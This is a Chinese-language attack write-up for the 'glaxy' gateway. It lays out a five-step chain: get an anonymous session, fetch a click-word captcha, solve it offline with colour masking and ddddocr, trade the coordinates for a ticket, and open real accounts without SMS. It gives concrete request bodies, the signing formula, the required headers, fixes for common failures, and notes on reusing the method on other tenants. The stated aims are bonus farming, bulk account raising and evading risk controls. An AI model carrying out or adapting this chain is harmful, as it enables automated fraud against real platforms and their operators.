# glaxy 网关 _glaxy_344a78_ 点选文字验证码全自动破解 + 零短信注册批量造号

## 漏洞概述
注册链路 `captchaType=2`（点选文字验证码）无任何抗自动化设计：无行为/轨迹校验、无环境检测，
服务端仅校验提交的 `base64(JSON 坐标数组)` 是否命中指定汉字。配合注册策略
`VERIFY_PHONE_BY_LOGINANE=0`（零短信），可在一轮编排内：匿名取会话 → 取图 → 离线解题 →
validateCaptcha 换 ticket → createRealAccount 直接开出正式账号（rfCode、customerType=1），
全程不调用任何发码接口。攻击者可无限次自动化注册，用于薅注册赠送/体验金、批量养号、
风控规避，并可作为绑卡/提现等写面的前置。

## 前置条件
- 无需任何账号/凭据：`POST /_glaxy_344a78_/webToken` 匿名取会话即可。
- `productId=PCHas53duTI4rGn45WSWRM2Dnv0XWvxc`（从注册页前端请求中取，换站点会变）。
- 签名口径：`sign = md5(降序重排 body JSON + qid + appId + "1.0.0" + token + u2token)`，
  请求头必须带 `needEncrypt:1 / appId / domainName / qid / v / token / deviceId`，
  `Origin + Referer` 必带（缺了会被网关拒）。
- 响应体加密（needEncrypt:1 时 body.info 为 base64，前端同款算法解出 JSON）。
- OCR/图像：`PIL + cv2 + ddddocr(beta=True)`。

## 五步复现链（实测 4 发请求 + 1 步离线解题）
### ① 匿名取网关会话
```
POST https://g1.<域名>/_glaxy_344a78_/webToken
body {"productId":"PCHas..."}
→ errCode=0000，body(encrypted) 解出 info base64 → {token, u2token, deviceId}
```
判据：0000 + 解出三个字段。无需登录态。

### ② 取点选验证码图（无门禁）
```
POST /_glaxy_344a78_/captcha/generateCaptcha
body {"productId":"PCHas...","use":1}
→ 0000 body {image:<base64 png 377x110>, captchaId, specifyWordNum:3}
```
判据：拿到 377x110 复合图（上方候选字 + 下方提示行）与 captchaId。

### ③ 离线解题（颜色掩码分段 + ddddocr 旋转搜索）
1. 用颜色掩码把图分离成「候选字区」与「提示行」两块，逐字连通域切分。
2. 对每个候选字小图做 0~360° 旋转步进搜索，用 `ddddocr` 文本匹配打分，取最高分角度
   （实测置信度 0.98~1.00，候选=择/饶/页/涌）。
3. 提示行同法识别（提示=择/页/饶），按提示顺序在候选区取对应字框中心坐标：
   `[(46.5,46.5),(187.5,53.0),(117.5,51.5)]`（择→页→饶）。

### ④ 提交坐标换 ticket（核心绕过点）
```
POST /_glaxy_344a78_/captcha/validateCaptcha
body {"productId":"PCHas...","captcha":"base64([{x,y},{x,y},{x,y}])",
      "captchaId":"59096c87816048239df03de1dd448e1d","use":1,"loginName":""}
→ {"validateResult":1,"ticket":"868347029525fc06"}
```
判据：`validateResult=1` 且下发 16 位 ticket。坐标是纯 JSON 数字数组 base64 后直传，
无轨迹/时序字段 → 证明服务端零行为校验。

### ⑤ 零短信开出正式账号
```
POST /_glaxy_344a78_/customer/createRealAccount
body {"productId":"PCHas...","captcha":"<ticket>","captchaId":"<captchaId>",
      "mobileNo":"RSA(152 段随机号)","password":"RSA(<密码>)","phonePrefix":"0086",
      "loginName":"m92609489","registerUrl":"/mk/register","refererDomain":"",
      "validateId":"","messageId":"","parentId":"","referralCode":"","tgUid":"","paToken":""}
→ body 无 errCode，解出 {"rfCode":"1056174935","loginName":"m92609489",
   "customerType":1,"mobileNoBind":"0","authenBind":"0","faType":0,"currency":"CNY"}
```
判据：返回 rfCode + customerType=1 即成号；`mobileNoBind=0`/`authenBind=0` 说明
手机号/实名均未强制绑定（策略 VERIFY_PHONE_BY_LOGINANE=0），全程零短信。

## 失败时的常见原因
- **签名错（GW_880102 类）**：降序重排漏了 token/u2token 拼接顺序，或 qid 与头不一致。
- **网关拒（GW_899998 非法访问）**：漏 `Origin/Referer/domainName` 头，或命名空间前缀
  `/_glaxy_344a78_/` 写错（不同租户实例前缀不同，先从前端请求确认）。
- **validateResult=0**：候选字/提示字识别错，或点击顺序没按提示行排；识别置信度低时
  重新取图比硬试坐标更省请求。
- **注册被拒**：captcha ticket 与 captchaId 必须来自同一次 generateCaptcha；
  mobileNo/password 必须 RSA 加密成 152 段密文；productId 换站必换。

## 复用要点
- 点选文字验证码（click-word captcha）只要有「generateCaptcha→validateCaptcha」两个明文
  接口且无轨迹字段，即等价于普通 OCR：取图→离线识别→坐标数组回填。
- 该打法只依赖网关协议（glaxy 家族多租户通用：webToken + sign + needEncrypt），
  换实例只需改命名空间前缀与 productId。
- 实测产物：完整请求/响应落盘 `data/tasks/32/i9571/rq_*.json`，脚本
  `run_live.py / solve_click.py / gw.py`。